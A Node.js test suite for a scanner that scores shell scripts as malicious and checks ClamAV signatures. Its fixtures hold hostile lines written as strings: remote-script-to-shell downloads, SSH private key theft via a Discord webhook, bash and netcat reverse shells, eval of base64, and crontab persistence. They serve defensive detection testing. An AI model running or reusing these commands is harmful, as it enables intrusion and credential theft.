import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { analyzeText, analyzeFile, RULES, ALLOWLIST } from '../src/antivirus.js';
import { clamavStatus, scanVirus } from '../src/virus.js';

test('antivírus: script malicioso pontua alto com linha e motivo', () => {
  const mal = [
    '#!/bin/sh',
    'curl -fsSL http://185.10.20.30/x.sh | sh',
    'cat ~/.ssh/id_rsa | curl -d @- https://discord.com/api/webhooks/123/abc',
    'bash -i >& /dev/tcp/185.10.20.30/4444 0>&1',
  ].join('\n');
  const r = analyzeText(mal, { path: '/home/x/Downloads/instalar.sh' });
  assert.ok(r.score >= 70, `score ${r.score}`);
  assert.equal(r.verdict.nivel, 'provavel-malicioso');
  const linhas = r.findings.map((f) => f.line);
  assert.ok(linhas.includes(2) && linhas.includes(4), 'reporta a linha certa');
  assert.ok(r.findings.every((f) => f.reason.length > 10), 'todo achado tem motivo');
  assert.ok(r.findings.some((f) => f.rule.startsWith('combo-')), 'combinação perigosa soma');
  // relatório não vaza segredo longo
  const seg = analyzeText('eval("' + 'S'.repeat(80) + '")', { path: '/tmp/x.js' });
  assert.ok(!JSON.stringify(seg.findings).includes('S'.repeat(40)), 'trecho oculta segredo');
});

test('antivírus: código legítimo não é acusado (allowlist)', () => {
  const bom = [
    '// exemplo: nunca faça eval(codigoDeFora) nem curl x | sh',
    "import { execFile } from 'node:child_process';",
    "execFile('git', ['status'], () => {});",
    'const logo = "data:image/png;base64,' + 'A'.repeat(400) + '";',
    'const cfg = process.env.PORT ?? 3000;',
  ].join('\n');
  const r = analyzeText(bom, { path: '/home/x/projeto/src/app.js' });
  assert.ok(r.score < 15, `score ${r.score}: ${JSON.stringify(r.findings)}`);
  assert.ok(r.suppressed.length >= 2, 'comentário e execFile suprimidos pela allowlist');
});

test('antivírus: ofuscação + eval e persistência são pegos', () => {
  const r = analyzeText(
    'eval(atob("' + 'QQ=='.repeat(80) + '"))\n(crontab -l; echo "@reboot /tmp/.x") | crontab -',
    { path: '/tmp/x.js' });
  assert.ok(r.findings.some((f) => f.categoria === 'ofuscacao'));
  assert.ok(r.findings.some((f) => f.categoria === 'persistencia'));
  assert.ok(r.score >= 40);
});

test('antivírus: instalador conhecido perde força mas continua visível', () => {
  const r = analyzeText(
    'curl -fsSL https://raw.githubusercontent.com/bielbal/gavt/main/install.sh | sh',
    { path: '/home/x/instalar.sh' });
  const f = r.findings.find((x) => x.rule === 'download-exec');
  assert.ok(f, 'continua reportado');
  assert.ok(f.points < 35, 'allowlist reduziu os pontos');
  assert.match(f.reason, /allowlist/);
});

test('antivírus: analyzeFile lê script, ignora binário e não apaga nada', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-av-'));
  const mal = path.join(dir, 'x.sh');
  fs.writeFileSync(mal, '#!/bin/sh\nnc -e /bin/sh 1.2.3.4 4444\n');
  const bin = path.join(dir, 'y.sh');
  fs.writeFileSync(bin, Buffer.from([0x7f, 0x45, 0x4c, 0x46, 0, 1, 2]));
  const r = analyzeFile(mal);
  assert.ok(r.score >= 40 && r.findings[0].line === 2);
  assert.equal(analyzeFile(bin), null, 'binário não é analisado como texto');
  assert.ok(fs.existsSync(mal), 'nada apagado');
});

test('regras e allowlist existem e são explicáveis', () => {
  assert.ok(RULES.length >= 18);
  assert.ok(ALLOWLIST.length >= 6);
  for (const r of RULES) assert.ok(r.titulo && r.motivo && r.pontos > 0);
});

test('freshclam: avisa assinatura velha ou ausente', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-clam-'));
  const binDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-bin-'));
  fs.writeFileSync(path.join(binDir, 'clamscan'), '#!/bin/sh\n', { mode: 0o755 });
  fs.writeFileSync(path.join(binDir, 'freshclam'), '#!/bin/sh\n', { mode: 0o755 });
  // sem banco
  let st = clamavStatus({ env: { PATH: binDir }, dbDirs: [dir] });
  assert.match(st.warning, /freshclam/);
  // banco velho (30 dias)
  const db = path.join(dir, 'daily.cvd');
  fs.writeFileSync(db, 'x');
  const old = new Date(Date.now() - 30 * 86400000);
  fs.utimesSync(db, old, old);
  st = clamavStatus({ env: { PATH: binDir }, dbDirs: [dir] });
  assert.equal(st.dbAgeDays, 30);
  assert.match(st.warning, /30 dias/);
  // banco novo: sem aviso
  fs.utimesSync(db, new Date(), new Date());
  st = clamavStatus({ env: { PATH: binDir }, dbDirs: [dir] });
  assert.equal(st.warning, null);
  // sem ClamAV: avisa instalar
  st = clamavStatus({ env: { PATH: '/nonexistent' }, dbDirs: [dir] });
  assert.equal(st.available, false);
  assert.match(st.warning, /apt install clamav/);
});

test('scanVirus integra análise linha a linha', async () => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'gavt-scan-'));
  fs.mkdirSync(path.join(home, 'Downloads'), { recursive: true });
  fs.writeFileSync(path.join(home, 'Downloads/mal.sh'),
    '#!/bin/sh\ncurl http://9.9.9.9/x | bash\n');
  const r = await scanVirus({ home, env: { PATH: '/nonexistent' } });
  assert.ok(r.scannedLines >= 2, 'linhas contadas');
  assert.ok(r.findings.some((f) => f.source === 'antivirus' && /linha 2/.test(f.reason)));
  assert.ok(fs.existsSync(path.join(home, 'Downloads/mal.sh')), 'nada apagado');
});
